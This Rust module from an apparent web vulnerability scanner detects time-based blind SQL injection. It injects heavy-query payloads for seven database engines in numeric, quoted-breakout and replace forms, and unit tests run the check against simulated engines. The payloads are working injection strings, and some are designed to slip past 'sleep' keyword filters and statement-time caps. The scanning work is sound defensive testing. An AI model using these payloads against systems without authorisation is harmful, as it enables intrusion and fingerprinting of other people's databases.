//! Heavy-query time-based SQL injection: a WebProbe extra check (not in
//! Burp), run when Burp's sleep-based list misses.
//!
//! Burp's time-based list (`sql.rs`) holds sleep payloads for MySQL, MSSQL
//! and PostgreSQL only, and waits for a 20 s delay. Engines with no sleep
//! function (SQLite, H2, HSQLDB, DB2), Oracle (whose delay is
//! `DBMS_PIPE.RECEIVE_MESSAGE`), a MySQL filtered on the word `sleep`, and a
//! backend that caps statement time below 20 s are all missed. Here each
//! engine's own work primitive is bounded by a row count, and a hit must
//! scale: the response time has to grow with the bound.

use super::{Outcome, Probe, Sent, TimedSend};
use std::time::Duration;

/// One engine's payload. `{n}` is the work bound: `rate` units take about
/// one second.
#[derive(Clone, Copy, Debug)]
pub struct HeavyPayload {
    pub db: &'static str,
    pub expr: &'static str,
    pub rate: u64,
}

pub static HEAVY: &[HeavyPayload] = &[
    HeavyPayload {
        db: "MySQL",
        expr: "SELECT BENCHMARK({n},MD5(1))",
        rate: 4_000_000,
    },
    HeavyPayload {
        db: "Oracle",
        expr: "SELECT DBMS_PIPE.RECEIVE_MESSAGE(CHR(65),{n}) FROM SYS.DUAL",
        rate: 1,
    },
    HeavyPayload {
        db: "PostgreSQL",
        expr: "SELECT COUNT(*) FROM GENERATE_SERIES(1,{n})",
        rate: 10_000_000,
    },
    HeavyPayload {
        db: "SQLite",
        expr: "WITH RECURSIVE C(X) AS (SELECT 1 UNION ALL SELECT X+1 FROM C WHERE X<{n}) SELECT COUNT(*) FROM C",
        rate: 4_000_000,
    },
    HeavyPayload {
        db: "H2",
        expr: "SELECT COUNT(*) FROM SYSTEM_RANGE(1,{n})",
        rate: 10_000_000,
    },
    HeavyPayload {
        db: "HSQLDB",
        expr: "SELECT COUNT(*) FROM (SELECT 1 FROM INFORMATION_SCHEMA.SYSTEM_COLUMNS A, INFORMATION_SCHEMA.SYSTEM_COLUMNS B LIMIT {n}) T",
        rate: 2_000_000,
    },
    HeavyPayload {
        db: "IBM DB2",
        expr: "SELECT COUNT(*) FROM (SELECT 1 FROM SYSIBM.SYSCOLUMNS A, SYSIBM.SYSCOLUMNS B FETCH FIRST {n} ROWS ONLY) T",
        rate: 10_000_000,
    },
];

/// How the expression is placed in the value.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Form {
    /// `<value> AND 1<=(<expr>)`, for a number in the statement.
    Numeric,
    /// `<value>' AND 1<=(<expr>) AND 'a'='a`, for a quoted string.
    Quoted,
    /// `(<expr>)` in place of the value, for a sort key or column list.
    Replace,
}

impl Form {
    fn place(self, value: &str, expr: &str) -> String {
        match self {
            Form::Numeric => format!("{value} AND 1<=({expr})"),
            Form::Quoted => format!("{value}' AND 1<=({expr}) AND 'a'='a"),
            Form::Replace => format!("({expr})"),
        }
    }
}

/// The forms worth trying for a value: an integer is a number in the
/// statement, anything else a string; every value may be a sort key.
pub fn forms_for(value: &str) -> &'static [Form] {
    if super::sql::value_is_integer(value) {
        &[Form::Numeric, Form::Replace]
    } else {
        &[Form::Quoted, Form::Replace]
    }
}

/// Short and long work, in delay-seconds. A real backend caps statements
/// at a few seconds more often than at 20, so these stay well under that.
pub const SHORT_S: u64 = 2;
pub const LONG_S: u64 = 4;

/// A confirmed heavy-query injection.
pub struct HeavyHit<E> {
    pub db: &'static str,
    /// The long attack payload as submitted.
    pub payload: String,
    pub sent: Sent<E>,
    pub control_ms: u64,
    pub short_ms: u64,
}

/// Renders payloads. Each render adds a fresh offset to the bound so no two
/// probes are the same statement: H2 answers an exact repeat from its result
/// cache, which would make a repeated attack come back fast.
struct Renderer {
    seq: u64,
}

impl Renderer {
    fn render(&mut self, p: &HeavyPayload, form: Form, value: &str, secs: u64) -> String {
        self.seq += 1;
        let n = if p.rate == 1 {
            // A bound in seconds (Oracle's pipe wait): zero work is 0.
            secs
        } else if secs == 0 {
            // Zero work, but never 0 (HSQLDB reads LIMIT 0 as no limit).
            self.seq
        } else {
            secs * p.rate + self.seq
        };
        form.place(value, &p.expr.replace("{n}", &n.to_string()))
    }
}

fn slow(p: &Probe, reference_ms: u64, need_ms: u64) -> bool {
    p.timed_out || p.elapsed_ms.saturating_sub(reference_ms) >= need_ms
}

/// Tests one payload: the long attack first (most payloads stop here), then
/// a zero-work control, the short attack and the long attack again. The
/// short attack must be slow against the control and the long one slower
/// than the short one by most of the difference in work.
fn test_one<S: TimedSend>(
    s: &mut S,
    r: &mut Renderer,
    p: &HeavyPayload,
    form: Form,
    value: &str,
    baseline_ms: u64,
    unit: Duration,
) -> Outcome<HeavyHit<S::Evidence>> {
    let unit_ms = unit.as_millis() as u64;
    let timeout = unit * (LONG_S as u32 * 3) + Duration::from_millis(baseline_ms);
    let late = |probe: &Probe, reference_ms| slow(probe, reference_ms, LONG_S * unit_ms * 3 / 4);
    let first_look = r.render(p, form, value, LONG_S);
    let baseline_ms = match super::look(s, &first_look, timeout, baseline_ms, &late) {
        Outcome::Hit(reference_ms) => reference_ms,
        Outcome::Miss => return Outcome::Miss,
        Outcome::Stopped => return Outcome::Stopped,
    };
    // Rendered again: the look may have left its answer in a result cache.
    let long = r.render(p, form, value, LONG_S);
    let Some(first) = s.send(&long, timeout) else {
        return Outcome::Stopped;
    };
    if !late(&first.probe, baseline_ms) {
        return Outcome::Miss;
    }
    let control = r.render(p, form, value, 0);
    let Some(c) = s.send(&control, timeout) else {
        return Outcome::Stopped;
    };
    if c.probe.timed_out || c.probe.elapsed_ms > baseline_ms + unit_ms {
        return Outcome::Miss;
    }
    let short = r.render(p, form, value, SHORT_S);
    let Some(a1) = s.send(&short, timeout) else {
        return Outcome::Stopped;
    };
    if a1.probe.timed_out || !slow(&a1.probe, c.probe.elapsed_ms, SHORT_S * unit_ms * 3 / 5) {
        return Outcome::Miss;
    }
    let again = r.render(p, form, value, LONG_S);
    let Some(a2) = s.send(&again, timeout) else {
        return Outcome::Stopped;
    };
    if !slow(
        &a2.probe,
        a1.probe.elapsed_ms,
        (LONG_S - SHORT_S) * unit_ms / 2,
    ) {
        return Outcome::Miss;
    }
    Outcome::Hit(HeavyHit {
        db: p.db,
        payload: long,
        sent: first,
        control_ms: c.probe.elapsed_ms,
        short_ms: a1.probe.elapsed_ms,
    })
}

/// Every engine in [`HEAVY`] order, each form for the value; the first
/// confirmed payload wins. `unit` is one delay-second (tests shrink it).
pub fn run_sql_heavy_check<S: TimedSend>(
    s: &mut S,
    value: &str,
    baseline_ms: u64,
    unit: Duration,
) -> Outcome<HeavyHit<S::Evidence>> {
    let mut r = Renderer { seq: 0 };
    for p in HEAVY {
        for &form in forms_for(value) {
            match test_one(s, &mut r, p, form, value, baseline_ms, unit) {
                Outcome::Miss => {}
                other => return other,
            }
        }
    }
    Outcome::Miss
}

/// The issue detail for a heavy-query hit.
pub fn heavy_detail<E>(
    hit: &HeavyHit<E>,
    field: &str,
    field_short: &str,
    baseline_ms: u64,
) -> String {
    let long_ms = hit.sent.probe.elapsed_ms;
    format!(
        "The {field} appears to be vulnerable to SQL injection attacks. The payload <b>{}</b> was submitted in the {field_short}. The payload makes the database do a bounded amount of work, and the response time grew with the bound: <b>{}</b> milliseconds with no work, <b>{}</b> milliseconds with the short bound and <b>{}</b> milliseconds with the long bound, compared with <b>{baseline_ms}</b> milliseconds for the original request.<br><br>The database appears to be {}.",
        super::payload_html(&hit.payload),
        hit.control_ms,
        hit.short_ms,
        if hit.sent.probe.timed_out {
            "more than the timeout".to_string()
        } else {
            long_ms.to_string()
        },
        hit.db,
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A simulated engine: work units read from the payload, slept at
    /// `rate` units per unit of time, capped.
    struct Sim {
        db: &'static str,
        log: Vec<String>,
        unit_ms: u64,
        seen: std::collections::HashSet<String>,
        cache: bool,
        constant_ms: u64,
    }

    impl TimedSend for Sim {
        type Evidence = String;
        fn send(&mut self, payload: &str, _t: Duration) -> Option<Sent<String>> {
            self.log.push(payload.to_string());
            let p = HEAVY.iter().find(|p| p.db == self.db).unwrap();
            let prefix = p.expr.split("{n}").next().unwrap();
            let mut ms = self.constant_ms;
            if let Some(i) = payload.find(prefix) {
                let n: u64 = payload[i + prefix.len()..]
                    .chars()
                    .take_while(char::is_ascii_digit)
                    .collect::<String>()
                    .parse()
                    .unwrap();
                let fresh = self.seen.insert(payload.to_string());
                if fresh || !self.cache {
                    ms += (n * self.unit_ms / p.rate).min(6 * self.unit_ms);
                }
            }
            Some(Sent {
                probe: Probe {
                    elapsed_ms: ms,
                    timed_out: false,
                },
                evidence: payload.to_string(),
            })
        }
        fn may_delay(
            &mut self,
            payload: &str,
            timeout: Duration,
            late: &dyn Fn(&Probe) -> bool,
        ) -> Option<bool> {
            self.send(payload, timeout).map(|sent| late(&sent.probe))
        }
    }

    fn sim(db: &'static str) -> Sim {
        Sim {
            db,
            log: vec![],
            unit_ms: 20,
            seen: Default::default(),
            cache: false,
            constant_ms: 1,
        }
    }

    const UNIT: Duration = Duration::from_millis(20);

    #[test]
    fn each_engine_is_found_through_its_own_primitive() {
        for p in HEAVY {
            let mut s = sim(p.db);
            match run_sql_heavy_check(&mut s, "7", 1, UNIT) {
                Outcome::Hit(h) => assert_eq!(h.db, p.db),
                _ => panic!("{} not found", p.db),
            }
        }
    }

    #[test]
    fn a_result_cache_does_not_hide_the_repeat() {
        let mut s = sim("H2");
        s.cache = true;
        assert!(matches!(
            run_sql_heavy_check(&mut s, "1", 1, UNIT),
            Outcome::Hit(_)
        ));
        let distinct: std::collections::HashSet<_> = s.log.iter().collect();
        assert_eq!(
            distinct.len(),
            s.log.len(),
            "every probe is a new statement"
        );
    }

    #[test]
    fn a_constant_slow_backend_is_not_reported() {
        // 200 ms for every request whatever it carries: the baseline was
        // measured at the same pace, so no attack stands out.
        let mut s = sim("Oracle");
        s.unit_ms = 0;
        s.constant_ms = 200;
        assert!(matches!(
            run_sql_heavy_check(&mut s, "7", 200, UNIT),
            Outcome::Miss
        ));
    }

    #[test]
    fn a_delay_that_does_not_scale_is_not_reported() {
        // Every probe that carries a payload takes the same 150 ms.
        struct Flat;
        impl TimedSend for Flat {
            type Evidence = ();
            fn send(&mut self, _p: &str, _t: Duration) -> Option<Sent<()>> {
                Some(Sent {
                    probe: Probe {
                        elapsed_ms: 150,
                        timed_out: false,
                    },
                    evidence: (),
                })
            }
        }
        assert!(matches!(
            run_sql_heavy_check(&mut Flat, "7", 1, UNIT),
            Outcome::Miss
        ));
    }

    #[test]
    fn forms_follow_the_value() {
        assert_eq!(forms_for("7"), &[Form::Numeric, Form::Replace]);
        assert_eq!(forms_for("seed"), &[Form::Quoted, Form::Replace]);
        assert_eq!(
            Form::Quoted.place("seed", "X"),
            "seed' AND 1<=(X) AND 'a'='a"
        );
        assert_eq!(Form::Replace.place("amount", "X"), "(X)");
    }
}
